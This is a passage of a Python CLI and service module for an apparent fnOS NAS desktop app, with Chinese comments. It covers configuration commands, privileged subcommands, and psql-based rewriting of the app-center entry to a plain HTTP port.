            values["panel_pwd"] = sys.stdin.readline().rstrip("\r\n")
        except Exception:
            pass
    if getattr(args, "keep_pwd", False):
        values["panel_pwd"] = current["panel_pwd"]
    # 面板密码语义（2026-12-11 用户拍板，取代旧版「留空 = 局域网免密」）：
    # 默认就有密码（admin / 123456789），首登强制改密；空值不再是「免密」，
    # 而是回落成默认口令（见 validate）。安装回调即使传空串，结果也是
    # 「有密码 + 待改密」，不会把面板敞开在局域网上。
    conf, err = validate(values)
    if err:
        print(err, file=sys.stderr)
        return 2
    write_conf(conf)
    # 旧版本曾有「安装时生成随机口令、写进 panel-initial-password 给用户看」
    # 那套。现在默认口令固定，这个文件留着只会让人拿过期口令去试，删掉。
    try:
        os.unlink(INITIAL_PWD_PATH)
    except OSError:
        pass
    if conf.get("nas_user"):
        apply_album_creds(conf)
    print("配置已保存")
    return 0


def cmd_setup(args):
    conf, err = validate({k: v for k, v in vars(args).items() if k in DEFAULTS})
    if err:
        print(err, file=sys.stderr)
        return 2
    write_conf(conf)
    ok, err = setup(conf)
    if not ok:
        print(err, file=sys.stderr)
        return 1
    print("安装完成")
    return 0


def cmd_desktop(args):
    ok, issue = desktop_action(args.action)
    if issue:
        print(issue, file=sys.stderr)
    return 0 if ok else 1


def cmd_autostart(args):
    apply_autostart("1" if args.enable in ("1", "true", "yes", "on") else "0")
    return 0


def cmd_status(args):
    print(json.dumps(collect_status(), ensure_ascii=False, indent=2))
    return 0


def cmd_validate(args):
    conf, err = validate({k: v for k, v in vars(args).items() if k in DEFAULTS})
    if err:
        print(err, file=sys.stderr)
        return 2
    print(json.dumps(conf, ensure_ascii=False))
    return 0


def build_parser():
    ap = argparse.ArgumentParser(prog="panel.py", description="fnos-desktop")
    sub = ap.add_subparsers(dest="cmd")

    def add_conf_opts(p, with_de=True):
        p.add_argument("--de", default=None, choices=sorted(DE_MAP.keys()))
        p.add_argument("--user", default=None)
        p.add_argument("--root-login", dest="root_login", default=None)
        p.add_argument("--audio", default=None)
        p.add_argument("--autostart", dest="autostart", default=None)
        p.add_argument("--stop-deps", dest="stop_deps", default=None)
        p.add_argument("--panel-pwd", dest="panel_pwd", default=None)

    p = sub.add_parser("serve")
    p.add_argument("--port", type=int,
                   default=int(os.environ.get("TRIM_SERVICE_PORT") or C_PORTS.PANEL))
    p.set_defaults(func=cmd_serve)

    p = sub.add_parser("setup")
    add_conf_opts(p)
    p.set_defaults(func=cmd_setup)

    p = sub.add_parser("apply")
    add_conf_opts(p)
    p.add_argument("--keep-pwd", dest="keep_pwd", action="store_true")
    # 审计 v2 F-16：口令不要出现在 argv（/proc/<pid>/cmdline 全机可读，
    # 任何本地账号 `ps` 一下就能看到）。改成从 stdin 读一行。
    p.add_argument("--panel-pwd-stdin", dest="panel_pwd_stdin",
                   action="store_true")
    p.set_defaults(func=cmd_apply)

    p = sub.add_parser("desktop")
    p.add_argument("action", choices=["start", "stop"])
    p.set_defaults(func=cmd_desktop)

    p = sub.add_parser("autostart")
    p.add_argument("--enable", required=True)
    p.set_defaults(func=cmd_autostart)

    # ---- 特权侧子命令：只由 /usr/lib/fntv/privileged/fntv 以 root 调用，
    #      不在面板命令行里对外暴露成任意参数入口。
    p = sub.add_parser("desktop-apply")
    p.set_defaults(func=cmd_desktop_apply)

    p = sub.add_parser("display-state")
    p.set_defaults(func=cmd_display_state)

    p = sub.add_parser("display-apply")
    p.add_argument("mode")
    p.set_defaults(func=cmd_display_apply)

    p = sub.add_parser("user-files")
    p.set_defaults(func=cmd_user_files)

    p = sub.add_parser("mediatv-apply")
    p.set_defaults(func=cmd_mediatv_apply)

    p = sub.add_parser("mediatv-state")
    p.set_defaults(func=cmd_mediatv_state)

    p = sub.add_parser("mediatv-login")
    p.set_defaults(func=cmd_mediatv_login)

    p = sub.add_parser("local-token-sync")
    p.set_defaults(func=cmd_local_token_sync)

    p = sub.add_parser("status-root")
    p.set_defaults(func=cmd_status_root)

    p = sub.add_parser("mic-boost")
    p.set_defaults(func=cmd_mic_boost)

    p = sub.add_parser("status")
    p.set_defaults(func=cmd_status)

    p = sub.add_parser("desktop-op")
    p.add_argument("action", choices=["start", "stop"])
    p.set_defaults(func=cmd_desktop_op)

    # 驱动体检 / 修复 / 回滚。apt 重装可能要几分钟，所以和 desktop-op 一样
    # 走「后台子进程 + 状态文件」，HTTP 侧只负责排队与回报。
    p = sub.add_parser("hw-op")
    p.add_argument("action", choices=["check", "install", "rollback"])
    p.set_defaults(func=lambda a: cmd_hw_op(a.action))

    p = sub.add_parser("install-now")
    p.set_defaults(func=lambda a: install_now())

    # 手动验启动画面用：splash start 顶上，看显示器；splash stop 收回。
    p = sub.add_parser("splash")
    p.add_argument("action", choices=["start", "stop", "status"])
    p.set_defaults(func=lambda a: cmd_splash(a.action))

    p = sub.add_parser("purge")
    p.set_defaults(func=lambda a: 0 if purge() else 1)

    # 卸载时专用：在应用文件被删之前把待卸包列表打印出来，供 uninstall_init
    # 固化进独立的执行器。运行期不能再依赖 panel.py。
    p = sub.add_parser("purge-plan")
    p.set_defaults(func=lambda a: cmd_purge_plan())

    # 升级收尾用：卸载侧的还原会把我们的开机主题删掉，安装不能等它三分钟，
    # 就排成这个后台任务，等锁释放后补部署再重建。
    p = sub.add_parser("plymouth-apply")
    p.set_defaults(func=lambda a: cmd_plymouth_apply())

    # 卸载时专用：输出登录用户名，供执行器清理本应用写进家目录的文件
    # （.xsessionrc / .xinputrc 等）。同样必须在应用文件被删之前取到。
    # BUG-1 修复：执行器会把该输出未转义插进 root heredoc，只允许输出
    # 合法用户名；配置被污染/损坏时输出空串，执行器按「未记录」处理。
    p = sub.add_parser("purge-plan-user")

    def _purge_plan_user():
        u = str(read_conf().get("user", "")).strip()
        print(u if USERNAME_RE.match(u) else "")

    p.set_defaults(func=lambda a: _purge_plan_user())

    p = sub.add_parser("validate")
    add_conf_opts(p)
    p.set_defaults(func=cmd_validate)
    return ap


_ENTRY_PORT = C_PORTS.PANEL
# ${host} 是 psql 里的变量，不在 Python 里替换；端口只在这一处拼进 SQL。
PORT_ENTRY_SQL = (
    ("appcenter",
     ("UPDATE app_service SET url='http://${host}:%d/',"
      " default_url='http://${host}:%d/',"
      " gateway_socket='', gateway_prefix=''"
      " WHERE service_name='fnos-desktop.Application';")
     % (_ENTRY_PORT, _ENTRY_PORT)),
    # entry.url 是 varchar(1024)，不是 jsonb：2.7.50 这里带了 ::jsonb 强转，
    # 整条 UPDATE 直接被 PostgreSQL 拒（column "url" is of type character
    # varying but expression is of type jsonb）——app_service 那条改了，
    # entry 这条没改，于是全新安装的机器点桌面图标还走网关式入口，只有
    # 等到 app-center 自己重启应用、按 app_service 重写 entry 才自愈。
    ("trim_sac",
     ("UPDATE entry SET state='running', gateway_socket='', gateway_prefix='',"
      ' url=\'{"protocol":"http","port":"%d","path":"/"}\''
      " WHERE service_name='fnos-desktop.Application';") % _ENTRY_PORT),
)

# 读回用（诊断）：把两个库里这条应用的实际入口原样取出来。
ENTRY_READ_SQL = (
    ("appcenter",
     "SELECT coalesce(url,'(null)')||' | gw='||coalesce(gateway_socket,'(null)')"
     "||' | pfx='||coalesce(gateway_prefix,'(null)')"
     " FROM app_service WHERE service_name='fnos-desktop.Application';"),
    ("trim_sac",
     "SELECT coalesce(state,'(null)')||' | '||coalesce(url,'(null)')"
     "||' | gw='||coalesce(gateway_socket,'(null)')"
     " FROM entry WHERE service_name='fnos-desktop.Application';"),
)


def _db_password():
    """数据库专用角色口令（安装脚本生成、0600 只给包用户）。"""
    try:
        with open(DB_PASS_FILE, encoding="utf-8") as fh:
            val = fh.read(200).strip()
    except OSError:
        return ""
    return val if 16 <= len(val) <= 128 else ""


def _psql(db, sql, timeout=30, read=False):
    """执行一条入口表 SQL：优先用专用角色 fntv_gw，其次（仅 row）退回 postgres。

    read=True 时用 -Atc 只取列值；否则把 SQL 经 stdin 交给 psql。
    """
    import shlex
    import subprocess
    pwd_ = _db_password()
    if pwd_:
        argv = ["psql", "-X", "-q", "-v", "ON_ERROR_STOP=1",
                "-U", DB_ROLE, "-d", db]
        argv += ["-Atc", sql] if read else ["-f", "/dev/stdin"]
        try:
            proc = subprocess.run(argv, input=sql.encode("utf-8"),
                                  stdout=subprocess.PIPE,
                                  stderr=subprocess.STDOUT,
                                  timeout=timeout, check=False,
                                  env=dict(os.environ, PGPASSWORD=pwd_))
            return proc.returncode, (proc.stdout or b"").decode("utf-8", "replace")
        except Exception as exc:                   # noqa: BLE001
            return 1, "ERR %r" % (exc,)
    if not am_root():
        return 1, "没有数据库口令文件（%s），且面板不是 root" % DB_PASS_FILE
    # 安装期（root）兜底：应用中心刚装好、专用角色还没建出来的那一次
    try:
        if read:
            r = subprocess.run(
                ["su", "-", "postgres", "-c",
                 "psql -d %s -Atc %s" % (db, shlex.quote(sql))],
                timeout=timeout, capture_output=True, text=True, check=False)
        else:
            with tempfile.NamedTemporaryFile("w", prefix="gwfix-",
                                             suffix=".sql", delete=False) as fh:
                fh.write(sql + "\n")
                path = fh.name
            os.chmod(path, 0o644)
            try:
                r = subprocess.run(
                    ["su", "-", "postgres", "-c",
                     "psql -d %s -q -v ON_ERROR_STOP=1 -f %s" % (db, path)],
                    timeout=timeout, capture_output=True, text=True, check=False)
            finally:
                try:
                    os.unlink(path)
                except OSError:
                    pass
        return r.returncode, (r.stdout or "") + (r.stderr or "")
    except Exception as exc:                       # noqa: BLE001
        return 1, "ERR %r" % (exc,)


def _entry_rows():
    """把两库的入口行读回来（只读，用于日志与诊断接口）。"""
    out = {}
    for db, sql in ENTRY_READ_SQL:
        rc, text = _psql(db, sql, timeout=20, read=True)
        out[db] = (text or "").strip() if rc == 0 else "ERR %s" % (text or "")[:200]
        if rc == 0 and not out[db]:
            out[db] = "(无此行)"
    return out



def _apply_port_entry():
    """把两个库的入口改成「裸端口 + 明文 http」（和 fn-music-tv 同款）。

    app_service.url = http://${host}:18620/、gateway_* 清空；
    entry.url = {"protocol":"http","port":"18620","path":"/"}。
    飞牛客户端读到的就是 protocol=http + port=18620，拼出来
    http://<NAS>:18620/，不碰 TLS，自签证书也就拦不到它。

    反过来说：只要入口是网关式（scheme 留空、path=/app/fnos-desktop/），
    客户端就拿主界面的 https 去补，NAS 的自签证书不被信任，点开应用只会
    显示「<主机> 拒绝连接」—— 2.7.48/2.7.49 两次翻车的根因就在这里。
    """
    ok = True
    for db, sql in PORT_ENTRY_SQL:
        rc, text = _psql(db, sql, timeout=30)
        if rc != 0:
            ok = False
            log("入口写入 %s 失败：%s" % (db, (text or "").strip()[:200]))
    # 写完读回：日志里直接留证据（哪库改成了什么），排障不用再猜。
    try:
        rows = _entry_rows()
        log("入口读回：app_service=%s ｜ entry=%s"
            % (rows.get("appcenter"), rows.get("trim_sac")))
    except Exception:                          # noqa: BLE001
        pass
    return ok


def _gateway_selfheal(delay=15):
    """启动期兜底：把入口修成端口式（后台延迟执行，幂等）。

    应用中心每次安装/升级/重扫都会重建 app_service 那一行，install_callback
    写完之后它还会再写一遍收尾，所以只能由活着的面板兜底：延迟 15 秒，
    排在应用中心收尾之后。

    实测教训：2.7.49 这个线程写的还是网关式，于是 cmd/gateway_fix.sh 刚改
    成的 http://host:18620/ 在 15 秒后又被它改回去，白折腾一轮。现在两处
    用同一套 SQL（PORT_ENTRY_SQL），谁最后写都是端口式。
    """
    import threading
    import time

    def run():
        time.sleep(delay)
        if _apply_port_entry():
            log("入口已修正为明文端口 http://<host>:%d/" % C_PORTS.PANEL)
        else:
            log("入口修正失败：应用中心里的地址可能仍是网关式")

    threading.Thread(target=run, name="gateway-selfheal", daemon=True).start()


def main():
    ap = build_parser()
    args = ap.parse_args()
    if not getattr(args, "func", None):
        ap.print_help()
        return 1
    # 面板常驻时兜底修网关（详见 _gateway_selfheal）。
    if "serve" in sys.argv[1:]:
        try:
            _gateway_selfheal()
        except Exception:                      # noqa: BLE001
            pass
        # 插件数据目录（/var/lib/fnos-tv）随面板起一次就够：老位置里的插件
        # 在这里搬过来，之后升级不再丢。
        if tv_plugin is not None:
            try:
                tv_plugin.ensure_data_root()
            except Exception as exc:           # noqa: BLE001
                log("插件数据目录初始化失败：%r" % (exc,))
        # 本机回环口令趁启动先落盘：桌面那边的语音问答第一句就能带上，
        # 不用等谁先撞一次 401 才生成（见 local_auth.py）。
        if local_auth is not None:
            try:
                local_auth.ensure()
            except Exception as exc:           # noqa: BLE001
                log("本机口令初始化失败：%r" % (exc,))
    try:
        return args.func(args) or 0
    except Exception as exc:  # noqa: BLE001
        print("执行失败: %s" % exc, file=sys.stderr)
        return 1


if __name__ == "__main__":
    sys.exit(main())